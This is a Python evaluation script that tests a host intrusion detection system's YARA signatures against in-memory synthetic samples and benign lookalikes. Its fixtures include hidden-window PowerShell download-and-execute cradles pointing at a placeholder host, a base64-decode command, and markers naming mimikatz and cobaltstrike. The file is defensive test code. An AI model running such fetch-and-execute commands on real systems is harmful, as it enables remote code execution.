"""YARA signature sanity check & attribution evaluator.

By default, seeds a temporary SignatureManager with the built-in rules,
reloads its persisted active rules, verifies the temporary manifest, and tests
the reloaded rules. This checks the same rule-loading path without reading or
changing the user's workspace artifacts.
Pass `--legacy` to inspect why the deprecated `signatures.py` ruleset
produced false positives on `ben_09` (Chocolatey) and `ben_10` (Age of Empires).

Run from the project folder:
    .\\.venv\\Scripts\\python.exe eval_yara.py

All samples are inert bytes held in memory. Nothing is written to disk or
executed. These synthetic samples validate rule behavior and attribution only
and do not measure real-world detection accuracy.
"""

from __future__ import annotations

import argparse
import os
import tempfile
import shutil
from typing import List, Tuple

import yara

from signature_manager import SignatureManager
from signatures import FILE_SIGNATURES as LEGACY_FILE_SIGNATURES

EVALUATION_SIGNING_KEY = b"HIDS_EVAL_ONLY_NOT_FOR_PRODUCTION"

# (name, content_bytes, expected_malicious_pattern, expected_rule_family)
SAMPLES: List[Tuple[str, bytes, bool, str]] = [
    # Malicious-pattern synthetic markers: expected to match.
    (
        "mal_01 IEX + DownloadString (like test.ps1)",
        b"powershell -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')\"",
        True,
        "RULE_SCRIPT_PS_DOWNLOAD_CRADLE_01",
    ),
    (
        "mal_02 Invoke-Expression + DownloadString (HTTP staging)",
        b"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://example.invalid/b')",
        True,
        "RULE_SCRIPT_GENERIC_DOWNLOADER_01",
    ),
    (
        "mal_03 Base64 decode + hidden window",
        b"powershell -WindowStyle Hidden -c [Convert]::FromBase64String($x)",
        True,
        "RULE_SCRIPT_OBFUSCATED_ENCODED_01",
    ),
    (
        "mal_04 IEX + DownloadString, no 'powershell' word (HTTP staging)",
        b"IEX ((New-Object Net.WebClient).DownloadString('http://example.invalid/c'))",
        True,
        "RULE_SCRIPT_GENERIC_DOWNLOADER_01",
    ),
    (
        "mal_05 fake EXE with 'mimikatz' marker",
        b"MZ" + b"\x00" * 60 + b"mimikatz",
        True,
        "RULE_PE_SUSPICIOUS_TOOL_MARKERS_01",
    ),
    (
        "mal_06 fake EXE with 'cobaltstrike' marker",
        b"MZ" + b"\x00" * 60 + b"cobaltstrike",
        True,
        "RULE_PE_SUSPICIOUS_TOOL_MARKERS_01",
    ),
    # Benign and hard negative lookalike samples: expected not to match.
    ("ben_01 simple Write-Host script", b'Write-Host "hello world"', False, "-"),
    ("ben_02 backup script (Copy-Item)", b"Copy-Item C:\\data D:\\backup -Recurse", False, "-"),
    (
        "ben_03 mentions powershell in a comment only",
        b"# run this with powershell as admin\nGet-Process",
        False,
        "-",
    ),
    (
        "ben_04 downloads a file (DownloadFile, not DownloadString)",
        b"(New-Object Net.WebClient).DownloadFile('https://example.com/x.zip','x.zip')",
        False,
        "-",
    ),
    ("ben_05 decodes a base64 config, no hidden window", b"$cfg=[Convert]::FromBase64String($s)", False, "-"),
    ("ben_06 batch file", b"@echo off\r\necho hello\r\npause", False, "-"),
    ("ben_07 python script", b"import os\nprint(os.getcwd())", False, "-"),
    (
        "ben_08 normal EXE (MZ, no markers)",
        b"MZ" + b"\x00" * 200 + b"This program cannot be run in DOS mode",
        False,
        "-",
    ),
    # Hard benign lookalikes matching legitimate workflows.
    (
        "ben_09 Chocolatey-style HTTPS installer (legit iex + DownloadString)",
        b"Set-ExecutionPolicy Bypass -Scope Process -Force; "
        b"iex ((New-Object System.Net.WebClient).DownloadString('https://example.com/install.ps1'))",
        False,
        "-",
    ),
    (
        "ben_10 legit game EXE containing the word 'Empires'",
        b"MZ" + b"\x00" * 60 + b"Age of Empires Launcher",
        False,
        "-",
    ),
    (
        "ben_11 PowerShell -Encoding UTF8 (must not match -enc)",
        b"powershell.exe -NoLogo -Command \"Get-Content app.log | Set-Content -Encoding UTF8 out.log\"",
        False,
        "-",
    ),
    (
        "ben_12 admin schtasks maintenance (no hidden/evasion flags)",
        b"schtasks /create /tn \"NightlyCheck\" /sc daily /tr \"powershell.exe -NoLogo -File C:\\Admin\\check.ps1\"",
        False,
        "-",
    ),
    (
        "ben_13 certutil certificate verify (no -urlcache)",
        b"certutil.exe -verify -urlfetch C:\\ProgramData\\Certs\\root.cer",
        False,
        "-",
    ),
    (
        "ben_14 security documentation prose mentioning mimikatz/bloodhound",
        b"# SOC Playbook\nReview endpoints for mimikatz or bloodhound during tabletop audits.\n",
        False,
        "-",
    ),
]


def evaluate_ruleset(use_legacy: bool = False) -> int:
    """Run deterministic in-memory evaluation and print explicit rule attribution."""
    tmp_dir = tempfile.mkdtemp(prefix="hids_eval_yara_")
    try:
        if use_legacy:
            rules = yara.compile(source=LEGACY_FILE_SIGNATURES)
            mgr = None
            label = "LEGACY standalone signatures.py (DEPRECATED)"
        else:
            manager_args = {
                "hash_indicators_path": os.path.join(tmp_dir, "hash_iocs.json"),
                "signatures_path": os.path.join(tmp_dir, "signatures_active.yara"),
                "manifest_path": os.path.join(tmp_dir, "signature_manifest.json"),
                "signing_key": EVALUATION_SIGNING_KEY,
            }
            seed_manager = SignatureManager(**manager_args)
            seed_status = seed_manager.get_status()
            if not seed_status.get("healthy"):
                raise RuntimeError(
                    f"Could not persist a healthy temporary signature set: {seed_status}"
                )
            if not all(os.path.isfile(path) for path in (manager_args["signatures_path"], manager_args["manifest_path"])):
                raise RuntimeError("Temporary SignatureManager did not persist its rules and signed manifest")

            # Reopen from disk so this evaluator checks the same compiled
            # active_rules object that runtime scanning consumes.
            mgr = SignatureManager(**manager_args)
            status = mgr.get_status()
            if not status.get("healthy") or mgr.active_rules is None:
                raise RuntimeError(f"Temporary active SignatureManager is unhealthy: {status}")
            rules = mgr.active_rules
            label = f"RELOADED TEMPORARY SignatureManager v{mgr.active_version}"

        print(f"Ruleset: {label}")
        print(f"{'RESULT':<6} {'SAMPLE':<68} EXPLICIT RULE ATTRIBUTION")
        print("-" * 125)

        tp = fp = fn = tn = 0
        for name, data, expected_malicious, expected_rule in SAMPLES:
            matches = rules.match(data=data)
            attributions = []
            for m in matches:
                if mgr is not None:
                    meta = mgr.get_rule_metadata(m.rule)
                    attributions.append(
                        f"{m.rule}@{meta.get('version', 'unknown')} "
                        f"[{meta.get('category', 'general')}/{meta.get('severity', 'High')}, conf={meta.get('confidence', 0.85)}]"
                    )
                else:
                    attributions.append(f"{m.rule} [legacy/{m.meta.get('severity', 'unknown')}]")

            flagged = bool(matches)
            matched_names = [m.rule for m in matches]
            if expected_malicious and flagged and (use_legacy or expected_rule in matched_names):
                result = "TP"
                tp += 1
            elif expected_malicious:
                result = "FN"
                fn += 1
            elif flagged:
                result = "FP"
                fp += 1
            else:
                result = "TN"
                tn += 1

            attr_text = "; ".join(attributions) if attributions else "-"
            print(f"{result:<6} {name:<68} {attr_text}")

        total = tp + fp + fn + tn
        recall = tp / (tp + fn) if (tp + fn) else 0.0
        precision = tp / (tp + fp) if (tp + fp) else 0.0
        fpr = fp / (fp + tn) if (fp + tn) else 0.0
        accuracy = (tp + tn) / total if total else 0.0

        print("\n===== SUMMARY =====")
        print(f"Samples: {total} | TP={tp} FN={fn} FP={fp} TN={tn}")
        print(f"Detection rate (recall)  : {recall:.0%}")
        print(f"Precision                : {precision:.0%}")
        print(f"False-positive rate      : {fpr:.0%}")
        print(f"Accuracy                 : {accuracy:.0%}")
        print("\nNote: Synthetic in-memory fixture check validates rule boundaries and attribution only.")
        print("These percentages do not represent real-world or zero-day detection effectiveness.")
        return 0 if (fp == 0 and fn == 0) else 1
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Evaluate HIDS YARA signatures on synthetic fixtures and hard lookalikes.")
    parser.add_argument("--legacy", action="store_true", help="Evaluate deprecated signatures.py rules for comparison.")
    args = parser.parse_args()
    raise SystemExit(evaluate_ruleset(use_legacy=args.legacy))
